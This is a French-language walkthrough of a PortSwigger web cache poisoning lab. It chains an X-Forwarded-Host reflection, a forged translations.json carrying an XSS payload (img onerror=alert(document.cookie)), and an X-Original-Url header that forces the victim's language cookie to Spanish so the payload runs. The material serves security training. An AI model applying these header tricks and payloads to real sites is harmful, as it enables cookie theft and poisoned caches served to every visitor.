---
icon: face-woozy
---

# Combinaison de vulnérabilités de web cache poisoning

### Combining web cache poisoning vulnerabilities

{% embed url="https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-combining-vulnerabilities" %}

On doit **empoisonner le cache de la page d’accueil** avec une version qui exécute **`alert(document.cookie)`** dans le navigateur du visiteur. La victime passe sur `/` environ **toutes les minutes** et **sa langue est l’anglais (cookie `lang=en`)**.

<figure><img src="../../.gitbook/assets/{0F619775-E191-4BEB-8BFF-7B48089C287E}.png" alt=""><figcaption></figcaption></figure>

### 1) Point d’entrée : la fonctionnalité de traduction côté client

Sur la page d’accueil, on observe :

* Une cookie `lang` (ex. `lang=es`) + `session=...`
* Un script de traduction : **`/resources/js/translations.js`**

{% code overflow="wrap" %}
```http
Cookie: lang=es; session=3AJsSQlcvMWoyYAD7DAbxUISdsu1rIFg
```
{% endcode %}

```javascript
function initTranslations(jsonUrl)
{
    const lang = document.cookie.split(';')
        .map(c => c.trim().split('='))
        .filter(p => p[0] === 'lang')
        .map(p => p[1])
        .find(() => true);

    const translate = (dict, el) => {
        for (const k in dict) {
            if (el.innerHTML === k) {
                el.innerHTML = dict[k];
            } else {
                el.childNodes.forEach(el_ => translate(dict, el_));
            }
        }
    }

    fetch(jsonUrl)
        .then(r => r.json())
        .then(j => {
            const select = document.getElementById('lang-select');
            if (select) {
                for (const code in j) {
                    const name = j[code].name;
                    const el = document.createElement("option");
                    el.setAttribute("value", code);
                    el.innerText = name;
                    select.appendChild(el);
                    if (code === lang) {
                        select.selectedIndex = select.childElementCount - 1;
                    }
                }
            }

            lang in j && lang.toLowerCase() !== 'en' && j[lang].translations && translate(j[lang].translations, document.getElementsByClassName('maincontainer')[0]);
        });
}
```

Ce script lit `lang` depuis les cookies, puis fait un `fetch()` vers un JSON :

```json
{
    "en": {
        "name": "English"
    },
    "es": {
        "name": "español",
        "translations": {
            "Return to list": "Volver a la lista",
            "View details": "Ver detailes",
            "Description:": "Descripción:"
        }
    },
    "cn": {
        "name": "中文",
        "translations": {
            "Return to list": "返回清單",
            "View details": "查看詳情",
            "Description:": "描述:"
        }
    },
    "ar": {
        "name": "عربى",
        "translations": {
            "Return to list": "العودة إلى القائمة",
            "View details": "عرض التفاصيل",
            "Description:": "وصف:"
        }
    },
    "en-gb": {
        "name": "Proper English",
        "translations": {
            "Return to list": "From whence you came",
            "View details": "Do me the honour of elaborating",
            "Description:": "Pontifications on the subject matter:"
        }
    },
    "ml": {
        "name": "മലയാളം",
        "translations": {
            "Return to list": "ലിസ്റ്റിലേക്ക് മടങ്ങുക",
            "View details": "വിശദാംശങ്ങൾ കാണുക",
            "Description:": "വിവരണം:"
        }
    },
    "hb": {
        "name": "עברית",
        "translations": {
            "Return to list": "חזור לרשימה",
            "View details": "הצג פרטים",
            "Description:": "תיאור:"
        }
    },
    "zl": {
        "name": "Ẕ̻͕̿̊ͤ̍ͅa͙l̗ͧg̮̤̰̘͇ȍ͇͕̳̙͙͉́̅̋̌̅",
        "translations": {
            "Return to list": "Re̹̰̘͉̹̪ͅt̬̫̜ȕͩ͒ͥͥr̃̉͒n ̎͂t͎͖̽͋o͖̟͚͙̲͐ͤͫ̎̓ ̼̟͈̭͉͎̂ͯ̔ͤͤ̏͐ͅliͤ͑ͧ̆̐̈̀sṭ̠̮̰͍̙͒̔͆̈ͤ̅",
            "View details": "V̖̮͙ͅi͇e͙̦w̭̣̫͇̦̬̰ ̓͑̓ͯ̔d͍͂e͚̮͖͍͖̠͙ͮͭ̉ͦ̏͌̆t̙͎̺͉a̳̖͔̱͉̱͑̆̌̃͊ͬi̯͚͙̼̹̮l̖͎͛̈́͒ͅs̒̒ͤ̽̒̀",
            "Description:": "D̳͔e̝ͩ̐ͅsc̗̱̼̤̬̎̓ͪͣͭ̐ͅr̪̝͖̙̱̄̓͌̓̚ip̭̦̭̰̻ͣ̓̽ͨ̚ț̤̝̻i̹̱̟̞͕̓̓ͬ̓ͬ̆ͅon̠͚͕̈́̋̓:"
        }
    },
    "fn": {
        "name": "Suomalainen",
        "translations": {
            "Return to list": "Palaa luetteloon",
            "View details": "Näytä kuvaus",
            "Description:": "Kuvaus:"
        }
    },
    "hw": {
        "name": "Ōlelo Hawaiʻi",
        "translations": {
            "Return to list": "Hoʻi i ka papa inoa",
            "View details": "E nānā i nā kikoʻī",
            "Description:": "ʻO keʻano:"
        }
    },
    "mm": {
        "name": "ဗမာ",
        "translations": {
            "Return to list": "စာရင်းသို့ပြန်သွားသည်",
            "View details": "အသေးစိတ်ကြည့်ရန်",
            "Description:": "ဖော်ပြချက်:"
        }
    }
}
```

Et `data.host` vient d’un bloc inline sur la home :

```http
<script>
     data = {"host":"0acc008b046bd245809803b8002b0061.web-security-academy.net","path":"/"}
</script>
```

Puis le script applique les traductions en remplaçant du texte via `innerHTML`, ce qui est important car ça peut transformer une “traduction” en **injection HTML** si on contrôle le JSON.

### Vulnérabilité n°1 : manipulation du host via `X-Forwarded-Host`

En ajoutant l’en-tête HTTP suivant

```http
X-Forwarded-Host: test.com
```

nous constatons que la valeur est reflétée dans `data.host`.

<figure><img src="../../.gitbook/assets/{8738A7F4-EB84-4AE4-BD88-1764A553A590}.png" alt=""><figcaption></figcaption></figure>

```javascript
<script>
    initTranslations('//' + data.host + '/resources/json/translations.json');
</script>
```

<figure><img src="../../.gitbook/assets/{107B9E1A-1046-4CDC-865C-95A76B09CAC8}.png" alt=""><figcaption></figcaption></figure>

Nous pouvons donc forcer le navigateur à charger le fichier :

```bash
/resources/json/translations.json
```

### 3. Vulnérabilité n°2 : XSS via le fichier de traduction JSON

Nous hébergeons sur l’exploit server un faux `translations.json` contenant une injection XSS dans une traduction, par exemple :

```json
{
    "en": {
        "name": "English"
    },
    "es": {
        "name": "español",
        "translations": {
            "Return to list": "Hola",
            "View details": "></a><img src=0 onerror=alert(document.cookie)>",
            "Description:": "Descripción:"
        }
    }
}
```

<figure><img src="../../.gitbook/assets/{445D19C6-63AA-4054-9F8A-8EF4502C0E23}.png" alt=""><figcaption></figcaption></figure>

Nous utilisons alors :

```http
X-Forwarded-Host: exploit-0a19004104f2d29e80b40256011c00b0.exploit-server.net/
```

La page d’accueil, servie depuis le cache, pointera désormais vers notre fichier JSON malveillant.

Le contenu de la traduction est donc interprété comme du HTML, ce qui permet l’exécution du JavaScript injecté.

<figure><img src="../../.gitbook/assets/{6925B92C-AD18-401B-AC72-DA0538F6357A}.png" alt=""><figcaption></figcaption></figure>

### 4. Limitation : la victime utilise la langue anglaise

Le script de traduction ne s’exécute que si :

* `lang !== 'en'`

Or, la victime a initialement `lang=en`.\
Même si nous contrôlons le fichier JSON, **l’XSS ne se déclenche pas tant que la langue n’est pas modifiée**.

Nous devons donc **forcer le passage en espagnol**.

### 5. Vulnérabilité n°3 : forcer le changement de langue via `X-Original-Url`

<figure><img src="../../.gitbook/assets/{21D57C8C-9241-4DB7-993C-5E7CE7818875}.png" alt=""><figcaption></figcaption></figure>

À l’aide de Param Miner, nous identifions l’en-tête vulnérable :

```http
X-Original-Url: /test
```

Nous envoyons une autre requête vers `/` avec :

* `X-Original-Url: /test` → `404 Not Found`

<figure><img src="../../.gitbook/assets/{6273E951-346B-4585-8BC2-6732D2C9A311}.png" alt=""><figcaption></figcaption></figure>

Le cache sert une réponse qui définit `lang=es` pour les visiteurs.

```http
X-Original-Url: /setlang\es
```

`X-Original-Url: /setlang\es` → `302 Found`

Cette route :

* Définit la cookie `lang=es`
* Redirige ensuite vers la page d’accueil

<figure><img src="../../.gitbook/assets/{B0586630-FB00-4ABE-A0A2-7465B2093BC5}.png" alt=""><figcaption></figcaption></figure>

#### Exécution du payload chez la victime

1. La victime visite `/`
2. La cookie `lang` passe à `es`
3. La page recharge le fichier `translations.json` depuis notre exploit server
4. La traduction malveillante est injectée dans le DOM
5. Le navigateur exécute :

<figure><img src="../../.gitbook/assets/{67B0120B-1D1F-4ACF-87A8-D889A63AEE0C}.png" alt=""><figcaption></figcaption></figure>
